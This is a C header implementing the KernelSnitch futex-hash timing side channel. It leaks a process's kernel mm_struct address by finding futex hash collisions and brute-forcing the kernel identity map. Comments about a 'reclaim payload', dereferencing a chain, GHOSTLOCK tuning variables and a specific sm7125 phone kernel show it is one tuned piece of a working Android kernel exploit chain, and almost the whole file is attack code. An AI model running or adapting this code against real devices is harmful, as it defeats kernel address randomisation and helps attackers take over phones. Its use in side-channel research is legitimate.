#pragma once

#include "timeutils.h"
#include "utils.h"
#include "futex_hash.h"

#include <linux/futex.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <unistd.h>
#include <stdint.h>
#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
#include <pthread.h>

#if !defined(__ARM) && !defined(__INTEL) && !defined(__AMD)
#define __INTEL
#endif

#define FUTEX_SZ (64ULL<<30)
#define FUTEX_MMAP_SZ (1ULL<<30)
#ifndef PAGE_SIZE
#define PAGE_SIZE 4096
#endif
#ifndef KS_PAGE_SIZE
#define KS_PAGE_SIZE PAGE_SIZE
#endif
#define APPENDED_FUTEXES 4096
#define MULITPLE 4
#if defined(__INTEL) || defined(__AMD)
#define IDENTITY_START 0xffff888000000000ULL
#define IDENTITY_END   0xffffc88000000000ULL
#define COARSE_SZ (1ULL << 30)
#elif defined(__ARM)
#define VA_BITS 39
#if VA_BITS==39
#ifndef KERNELSNITCH_IDENTITY_START
#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#endif
#ifndef KERNELSNITCH_IDENTITY_END
#define KERNELSNITCH_IDENTITY_END (KERNELSNITCH_IDENTITY_START + (64ULL<<30))
#endif
#define IDENTITY_START KERNELSNITCH_IDENTITY_START
#define IDENTITY_END   KERNELSNITCH_IDENTITY_END
// #define IDENTITY_END   0xffffffc000000000ULL
#elif VA_BITS==48
#define IDENTITY_START 0xffff000000000000ULL
#define IDENTITY_END   0xffff800000000000ULL
#else
#error "Unsupported VA_BITS (expected 39 or 48)"
#endif
#define COARSE_SZ (1ULL << 30)
#endif

enum kernelsnitch_state {
    KERNELSNITCH_NOT_INIT = 0,
    KERNELSNITCH_INIT,
    KERNELSNITCH_COLLISIONS_FOUND,
    KERNELSNITCH_COLLISIONS_NOT_FOUND,
    KERNELSNITCH_MM_FOUND,
    KERNELSNITCH_MM_NOT_FOUND,
    KERNELSNITCH_LAST,
};
char *kernelsnitch_strings[KERNELSNITCH_LAST] = {
    "not initialized",
    "initialized",
    "collisions found",
    "mm_struct found",
    "mm_struct not found",
};

struct kernelsnitch_shared_state {
    volatile size_t mm_struct_sz;
    volatile size_t mm_slab_order;
    volatile size_t verbose;

    /* Session 21: real SLUB geometry of mm_cachep (from /proc/slabinfo)
     * and the real futex hashsize used for candidate matching. */
    volatile size_t slab_stride;   /* s->size (object stride, e.g. 960) */
    volatile size_t slab_objs;     /* objperslab (e.g. 34) */
    volatile size_t slab_bytes;    /* pagesperslab * 4096 (e.g. 0x8000) */
    volatile size_t match_hashsize;/* real futex_hashsize (e.g. 2048) */

    size_t collisions;
    size_t thread_cnt;
    size_t cpu_cnt;
    size_t futex_hash_table_size;
    size_t total_futexes;

    volatile unsigned char *futexes;
    volatile unsigned char inc_futex[KS_PAGE_SIZE];

    volatile size_t *futex_addrs;
    volatile size_t *times;
    volatile size_t found;
    volatile size_t mm_struct;

    pthread_t *tids;
    size_t identity_diff;

    enum kernelsnitch_state state;

    int mte_enabled;
};

#define WAIT() do { for (size_t i = 0; i < 2; ++i) sched_yield(); } while (0)

/**
 * FUTEX syscall
 */
static int __futex(unsigned int *uaddr, int futex_op, unsigned int val, const struct timespec *timeout, unsigned int *uaddr2, unsigned int val3)
{
    return syscall(SYS_futex, uaddr, futex_op, val, timeout, uaddr2, val3);
}

/**
 * Do a private futex wait to increase the hash bucket of futex_hash(ks->inc_futex[id], current->mm_struct)
 * @arg arg.ks: shared KernelSnitch state
 * @arg arg.id: identifier of the futex user-space address to be used for the increase
 */
struct inc_arg {
    struct kernelsnitch_shared_state *ks;
    size_t id;
};
static void *__do_increase(void *arg)
{
    struct inc_arg *inc_arg = (struct inc_arg *)arg;
    struct kernelsnitch_shared_state *ks = inc_arg->ks;
    size_t id = inc_arg->id;
    SYSCHK(__futex((unsigned int *)&ks->inc_futex[id], FUTEX_WAIT_PRIVATE, 0, NULL, NULL, 0));
    free(inc_arg);
    return 0;
}

/**
 * Creates threads and put them to sleep to increase the chain of a hash bucket
 * @arg ks: shared KernelSnitch state
 * @arg id: identifier of the futex user-space address to be used for the increase
 * @arg amount: increase
 */
static void __increase(struct kernelsnitch_shared_state *ks, size_t id, size_t amount)
{
    pthread_t tid;
    for (size_t i = 0; i < amount; ++i) {
        struct inc_arg *inc_arg = calloc(1, sizeof(struct inc_arg));
        inc_arg->id = id;
        inc_arg->ks = ks;
        SYSCHK(pthread_create(&tid, 0, __do_increase, (void *)inc_arg));
    }
    WAIT();
}

/**
 * Simple compare
 */
#define REPEAT_MEASUREMENT 128
#define AVERAGE (1<<3)
static int __compare(const void *a, const void *b)
{
    return (*(size_t *)a - *(size_t *)b);
}

/**
 * Performs the non-destructive traversal of the hashbucket futex_hash(futex_addr, current->mm_struct)
 * @arg futex_addr: user-space address of the futex (required only to be a mapped memory)
 * @return averaged time of the futex wait operation
 */
static size_t __measure(size_t futex_addr)
{
    size_t t0;
    size_t t1;
    size_t time = 0;
    // do some simple signal processing and reject bad ones
    size_t __times[REPEAT_MEASUREMENT];
    for (size_t l = 0; l < REPEAT_MEASUREMENT; ++l) {
        sched_yield();
        t0 = rdtsc_begin();
        SYSCHK(__futex((unsigned int *)futex_addr, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0));
        t1 = rdtsc_end();
        __times[l] = t1 - t0;
    }
    qsort(__times, REPEAT_MEASUREMENT, sizeof(size_t), __compare);
    for (size_t l = 0; l < AVERAGE; ++l)
        time += __times[l];
    time /= AVERAGE;
    return time;
}

/**
 * Performs the bruteforce leak in the range [start, end]
 * @arg arg.ks: shared KernelSnitch state
 * @arg arg.range: range of the bruteforce attempt
 */
struct range {
    size_t id;
    size_t start;
    size_t end;
};
struct mm_leak_arg {
    struct kernelsnitch_shared_state *ks;
    struct range range;
};
static void *__mm_leak(void *arg)
{
    struct mm_leak_arg *mm_leak_arg = (struct mm_leak_arg *)arg;
    struct kernelsnitch_shared_state *ks = mm_leak_arg->ks;
    struct range *range = &mm_leak_arg->range;
    if (ks->verbose) pr_info("[% 3zd] start finding mm_struct [%016zx-%016zx]\n", range->id, range->start, range->end);
    /* Session 21 fix. The session-20 scan stepped candidates by
     * mm_struct_sz from an arbitrary base (aligns with a real SLUB
     * object only by luck, ~1/stride) and accepted a match under ANY
     * hash size starting at 256 (false positive ~2^-24 per candidate,
     * ~0.5 per full 8GB sweep). Retrospective check of runs 5-7: every
     * "found" address sat OFF the object lattice (page + k*960) — all
     * were false positives on live pages, so the reclaim payload never
     * reached page_base and the chain walk always dereferenced garbage.
     *
     * Fix: probe the exact object lattice (slab pages at slab_bytes
     * boundaries, objects at page + k*stride — geometry parsed from
     * /proc/slabinfo at setup) and match ONLY under the real
     * futex_hashsize (2048 on this build: 256 * possible_cpus(8),
     * futex_init disasm), where the false-positive rate is ~2^-33. */
    size_t stride = ks->slab_stride ? (size_t)ks->slab_stride : (size_t)ks->mm_struct_sz;
    size_t objs = ks->slab_objs ? (size_t)ks->slab_objs : 1;
    size_t slab_bytes = ks->slab_bytes ? (size_t)ks->slab_bytes : (4096UL << ks->mm_slab_order);
    uint32_t mhsz = ks->match_hashsize ? (uint32_t)ks->match_hashsize : 2048;
    size_t slab_base = (range->start + slab_bytes - 1) & ~(slab_bytes - 1);
    for (; (slab_base + slab_bytes) <= range->end && !ks->found; slab_base += slab_bytes) {
        for (size_t k = 0; k < objs && !ks->found; ++k) {
            size_t candidate = slab_base + k * stride;
            if (candidate + stride > slab_base + slab_bytes)
                break;
            int ok = 1;
            for (size_t i = 1; i < ks->collisions; ++i) {
                if (__futex_hash_from((size_t)ks->futex_addrs[0], candidate, mhsz) !=
                    __futex_hash_from((size_t)ks->futex_addrs[i], candidate, mhsz)) {
                    ok = 0;
                    break;
                }
            }
            if (ok) {
                if (ks->verbose)
                    pr_info("found mm_struct %016zx slab %016zx obj#%zu stride %zx hsz %u\n",
                            candidate, slab_base, k, stride, mhsz);
                ks->mm_struct = candidate;
                ks->found = 1;
            }
        }
    }
    free(mm_leak_arg);
    return 0;
}

/****************************************************************************************************************/
/* EXTERNAL FUNCTIONS                                                                                           */
/****************************************************************************************************************/

/* Session 21: read the real mm_cachep SLUB geometry from /proc/slabinfo
 * (readable by the shell user on this build). Returns 1 on success. */
int kernelsnitch_read_slab_geometry(size_t *stride, size_t *objs, size_t *slab_bytes)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    if (!f)
        return 0;
    char line[512];
    int ok = 0;
    while (fgets(line, sizeof(line), f)) {
        unsigned long ao = 0, no = 0, osz = 0, ops = 0, pps = 0;
        if (sscanf(line, "mm_struct %lu %lu %lu %lu %lu",
                   &ao, &no, &osz, &ops, &pps) == 5 &&
            osz && ops && pps) {
            *stride = osz;
            *objs = ops;
            *slab_bytes = pps * 4096UL;
            ok = 1;
            break;
        }
    }
    fclose(f);
    return ok;
}

/**
 * Setup phase of KernelSnitch
 * @arg __mm_struct_sz: sizeof(mm_struct) needed for the bruteforcing phase
 * @arg __mm_slab_order: the order of the mm_struct slab
 * @arg __thread_cnt: thread count used for the bruteforcing phase
 * @arg __collision_cnt: collision count to then try to correlate the mm_struct address to the user addresses
 * @arg __verbose: amount of print info (1...enabled; 0...disabled)
 * @arg __mte_enabled: is mte enabled on the victim system (1...enabled; 0...disabled)
 * @return shared KernelSnitch state
 */
struct kernelsnitch_shared_state *kernelsnitch_setup(size_t __mm_struct_sz, size_t __mm_slab_order, size_t __thread_cnt, size_t __collision_cnt, size_t __verbose, size_t __mte_enabled)
{
    struct kernelsnitch_shared_state *ks = SYSCHK(mmap(0, sizeof(struct kernelsnitch_shared_state), PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->mm_struct = -1;
    ks->mm_struct_sz = __mm_struct_sz;
    ks->mm_slab_order = __mm_slab_order;
    ks->slab_stride = __mm_struct_sz;
    ks->slab_objs = 0;
    ks->slab_bytes = 0;
    ks->match_hashsize = 0;
    {
        size_t stride = 0, objs = 0, bytes = 0;
        if (kernelsnitch_read_slab_geometry(&stride, &objs, &bytes)) {
            ks->slab_stride = stride;
            ks->slab_objs = objs;
            ks->slab_bytes = bytes;
            ks->mm_struct_sz = stride;
        } else {
            /* /proc/sabinfo/slabinfo unreadable: fall back to a full 64-byte
             * probe grid over each slab-sized block so the scan still
             * covers every possible object position. */
            size_t bytes = 4096UL << __mm_slab_order;
            ks->slab_stride = 64;
            ks->slab_objs = bytes / 64;
            ks->slab_bytes = bytes;
        }
    }
    ks->cpu_cnt = sysconf(_SC_NPROCESSORS_ONLN)*2;
    ks->thread_cnt = __thread_cnt;
    ks->collisions = __collision_cnt;
    ks->verbose = __verbose;
    ks->mte_enabled = __mte_enabled;

    // unfortunately I have to use a the kernelsnitch_shared_state and mmap(shared) as find collisions and bruteforce might be in different processes!!!
    ks->futex_hash_table_size = 256*sysconf(_SC_NPROCESSORS_ONLN);
    ks->total_futexes = ks->futex_hash_table_size*ks->collisions*MULITPLE;
    ks->times = (volatile size_t *)SYSCHK(mmap(0, sizeof(size_t)*ks->total_futexes, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->tids = (pthread_t *)SYSCHK(mmap(0, sizeof(pthread_t)*ks->thread_cnt, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->futexes = SYSCHK(mmap(0, FUTEX_SZ, PROT_NONE, MAP_ANON|MAP_PRIVATE|MAP_NORESERVE, -1, 0));
    for (size_t addr = 0; addr < FUTEX_SZ; addr += FUTEX_MMAP_SZ)
        SYSCHK(mmap((void *)((size_t)ks->futexes + addr), FUTEX_MMAP_SZ, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED|MAP_FIXED, -1, 0));
    ks->identity_diff = ((IDENTITY_END - IDENTITY_START)/ks->thread_cnt);

    ks->futex_addrs = (volatile size_t *)SYSCHK(mmap(0, sizeof(size_t)*(ks->collisions + 1), PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));

    if (ks->verbose) pr_info("parameters cpu (%zd) mm sz (%zx) slab stride/objs/bytes (%zx/%zd/%zx) thread cnt (%zd) collisions (%zd) mte %s\n",
        ks->cpu_cnt,
        ks->mm_struct_sz,
        (size_t)ks->slab_stride,
        (size_t)ks->slab_objs,
        (size_t)ks->slab_bytes,
        ks->thread_cnt,
        ks->collisions,
        ks->mte_enabled ? "enabled" : "disabled");
    pin_to_core(0);
    futex_init();
    /* match only under the real kernel futex_hashsize (4.14:
     * roundup_pow2(256*num_possible_cpus()) = 2048 on 8-cpu sm7125) */
    ks->match_hashsize = futex_hashsize;
    {
        unsigned long hsz_env = env_hex("GHOSTLOCK_KS_HSZ", 0);
        if (hsz_env) {
            ks->match_hashsize = hsz_env;
            if (ks->verbose)
                pr_info("ks match hashsize overridden to %zd\n", (size_t)hsz_env);
        }
        unsigned long grid_env = env_hex("GHOSTLOCK_KS_GRID", 0);
        if (grid_env) {
            /* diagnostic: probe every N bytes (superset of the object
             * lattice) — use 64 to cover any conceivable alignment */
            size_t bytes = ks->slab_bytes ? (size_t)ks->slab_bytes
                                          : (4096UL << __mm_slab_order);
            ks->slab_stride = grid_env;
            ks->slab_objs = bytes / grid_env;
            if (ks->verbose)
                pr_info("ks grid overridden to %zd bytes\n", (size_t)grid_env);
        }
    }

    ks->state = KERNELSNITCH_INIT;
    return ks;
}

/**
 * Find collisions for different user space futex addresses within one process and the piled-up hash bucket
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_find_collisions(struct kernelsnitch_shared_state *ks)
{
    #define ID 128
#ifndef KERNELSNITCH_THRESHOLD_MULT
#define KERNELSNITCH_THRESHOLD_MULT 10
#endif
    /* Session 21: the old loop took the FIRST three futexes over the
     * 10x threshold. On a busy phone, buckets holding OTHER processes'
     * waiters (bionic locks everywhere) sit at 3-10x the empty-bucket
     * baseline and poisoned the collision set almost every run — the
     * bruteforce then never matched the true mm. Select the TOP-3 by
     * measured time instead: the 4096-waiter pile bucket walks ~80x+
     * the baseline, an order above any foreign-waiter bucket. Also
     * count every slow futex: slow/total ~= 1/futex_hashsize, which
     * cross-checks the 2048 assumption on the live kernel. */
    size_t slow_count = 0;
    size_t scanned = 0;
    size_t best_idx[3] = {0, 0, 0};
    size_t best_time[3] = {0, 0, 0};
    size_t best_addr[3] = {0, 0, 0};
    size_t count = 0;
    size_t wanted;
    size_t futex_addr;
    size_t id;
    ASSERT_pr((ks->state == KERNELSNITCH_INIT), "wrong state\n");
    ASSERT_pr((ks->collisions >= 2), "need at least one collision\n");
    wanted = ks->collisions - 1;

    size_t approx_time = MIN(__measure((size_t)&ks->futexes[0]), __measure((size_t)&ks->futexes[KS_PAGE_SIZE+8]));

    // piled-up hash bucket ID 128
    // here, I append 4096 futexes to this hash bucket creating a distinction between most other empty or lightly populated ones
    __increase(ks, ID, APPENDED_FUTEXES);
    if (ks->verbose) pr_info("start finding collisisons\n");

    // find futex user space address which collide with the piled-up hash bucket ID 128
    ks->futex_addrs[0] = (size_t)&ks->inc_futex[ID];
    if (ks->verbose) pr_info("target    %016zx\n", ks->futex_addrs[0]);
    for (size_t i = 2; i < ks->total_futexes && count < wanted; ++i) {
        id = (i * KS_PAGE_SIZE) | (i * 8 % KS_PAGE_SIZE);
        if (id >= FUTEX_SZ)
            break;
        futex_addr = (size_t)&ks->futexes[id];
        scanned++;
        ks->times[i] = __measure(futex_addr);
        if (ks->times[i] > (approx_time*KERNELSNITCH_THRESHOLD_MULT)) {
            slow_count++;
            for (size_t slot = 0; slot < 3; ++slot) {
                if (ks->times[i] > best_time[slot]) {
                    /* shift the weaker slots down and insert */
                    for (size_t mv = 2; mv > slot; --mv) {
                        best_time[mv] = best_time[mv-1];
                        best_idx[mv] = best_idx[mv-1];
                        best_addr[mv] = best_addr[mv-1];
                    }
                    best_time[slot] = ks->times[i];
                    best_idx[slot] = i;
                    best_addr[slot] = futex_addr;
                    break;
                }
            }
            if (best_time[2] > (approx_time*KERNELSNITCH_THRESHOLD_MULT*3)) {
                count = wanted;
            }
        }
    }
    if (slow_count && scanned) {
        size_t est = scanned / slow_count;
        if (ks->verbose)
            pr_info("collision scan: scanned=%zd slow=%zd est_hashsize~%zd\n",
                    scanned, slow_count, est);
    }
    int good = 1;
    for (size_t slot = 0; slot < 3; ++slot) {
        if (!best_addr[slot] || best_time[slot] < (approx_time*30)) {
            good = 0;
        }
    }
    if (good) {
        for (size_t slot = 0; slot < wanted && slot < 3; ++slot) {
            ks->futex_addrs[1 + slot] = best_addr[slot];
            if (ks->verbose)
                pr_info("  %016zx (t=%zd, %zdx)\n", best_addr[slot],
                        best_time[slot], best_time[slot]/(approx_time ? approx_time : 1));
        }
        if (ks->verbose) pr_info("found %zd collisisons (top-%zd by time)\n", wanted, wanted);
        ks->state = KERNELSNITCH_COLLISIONS_FOUND;
    } else {
        pr_warning("collision set rejected: pile not dominant (best t=%zd/%zd approx)\n",
                   best_time[0], approx_time);
        ks->state = KERNELSNITCH_COLLISIONS_NOT_FOUND;
    }
}
size_t kernelsnitch_found_collisions(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_COLLISIONS_FOUND || ks->state == KERNELSNITCH_COLLISIONS_NOT_FOUND), "wrong state\n");
    return ks->state == KERNELSNITCH_COLLISIONS_FOUND;
}

/**
 * Brute-forcing phase, where it tests all mm_struct candidates and matches the hash collisions for this current candidate with the observed user space futex addresses
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_bruteforce(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_COLLISIONS_FOUND), "wrong state\n");
    if (ks->verbose) pr_info("start bruteforcing\n");
    reset_cpu_pin();

    for (size_t i = 0; i < ks->thread_cnt; ++i) {
        struct mm_leak_arg *mm_leak_arg = (struct mm_leak_arg *)SYSCHK(calloc(1, sizeof(struct mm_leak_arg)));
        mm_leak_arg->ks = ks;
        mm_leak_arg->range.id = i;
        mm_leak_arg->range.start = IDENTITY_START + ks->identity_diff*i;
        mm_leak_arg->range.end = IDENTITY_START + ks->identity_diff*(i+1);
        if ((mm_leak_arg->range.start % COARSE_SZ) != 0)
            mm_leak_arg->range.start = (mm_leak_arg->range.start & ~(COARSE_SZ - 1));
        if ((mm_leak_arg->range.end % COARSE_SZ )!= 0)
            mm_leak_arg->range.end = ((mm_leak_arg->range.end & ~(COARSE_SZ - 1)) + COARSE_SZ);
        SYSCHK(pthread_create(&ks->tids[i], 0, __mm_leak, mm_leak_arg));
    }
    for (size_t i = 0; i < ks->thread_cnt; ++i)
        pthread_join(ks->tids[i], 0);
    ks->state = (ks->mm_struct == (size_t)-1) ? KERNELSNITCH_MM_NOT_FOUND : KERNELSNITCH_MM_FOUND;
}

/**
 * Cleanup phase for KernelSnitch
 * @arg ks: shared KernelSnitch state
 * @return the found mm_struct or -1 for not found
 */
size_t kernelsnitch_cleanup(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_MM_FOUND || ks->state == KERNELSNITCH_MM_NOT_FOUND), "wrong state\n");
    munmap((void *)ks->times, sizeof(size_t)*ks->total_futexes);
    ks->times = 0;
    munmap((void *)ks->tids, sizeof(pthread_t)*ks->thread_cnt);
    ks->tids = 0;
    munmap((void *)ks->futex_addrs, sizeof(size_t)*(ks->collisions + 1));
    ks->futex_addrs = 0;
    munmap((void *)ks->futexes, FUTEX_SZ);
    ks->futexes = 0;
    size_t ret = ks->mm_struct;
    if (ks->verbose) pr_info("done\n");
    munmap(ks, sizeof(struct kernelsnitch_shared_state));
    return ret;
}

/**
 * Performs KernelSnitch
 * @arg __mm_struct_sz: sizeof(mm_struct) needed for the bruteforcing phase
 * @arg __mm_slab_order: the order of the mm_struct slab
 * @arg __thread_cnt: thread count used for the bruteforcing phase
 * @arg __collision_cnt: collision count to then try to correlate the mm_struct address to the user addresses
 * @arg __verbose: amount of print info (1...enabled; 0...disabled)
 * @arg __mte_enabled: is mte enabled on the victim system (1...enabled; 0...disabled)
 * @return the found mm_struct or -1 for not found
 */
size_t kernelsnitch_param(size_t __mm_struct_sz, size_t __mm_slab_order, size_t __thread_cnt, size_t __collision_cnt, size_t __verbose, size_t __mte_enabled)
{
    struct kernelsnitch_shared_state *ks = kernelsnitch_setup(__mm_struct_sz, __mm_slab_order, __thread_cnt, __collision_cnt, __verbose, __mte_enabled);
    if (ks->verbose) pr_info("===============================================\n");
    kernelsnitch_find_collisions(ks);
    if (ks->verbose) pr_info("===============================================\n");
    kernelsnitch_bruteforce(ks);
    if (ks->verbose) pr_info("===============================================\n");
    return kernelsnitch_cleanup(ks);
}

/**
 * Prints the current execution state KernelSnitch is in
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_print_state(struct kernelsnitch_shared_state *ks)
{
    pr_info("ks state: %s\n", kernelsnitch_strings[ks->state]);
}

/**
 * Prints the found collisions
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_print_collisions(struct kernelsnitch_shared_state *ks)
{
    pr_info("collisions:\n");
    for (size_t i = 2; i < ks->collisions; ++i) {
        size_t addr = ks->futex_addrs[i];
        pr_info("  %016zx\n", addr);
    }
}

/**
 * KernelSnitch
 * @arg __mm_struct_sz: sizeof(mm_struct) needed for the bruteforcing phase
 * @return: the found mm_struct address
 */
size_t kernelsnitch(size_t __mm_struct_sz, size_t __mm_slab_order)
{
    return kernelsnitch_param(__mm_struct_sz, __mm_slab_order, sysconf(_SC_NPROCESSORS_ONLN)*2, 16, 0, 0);
}
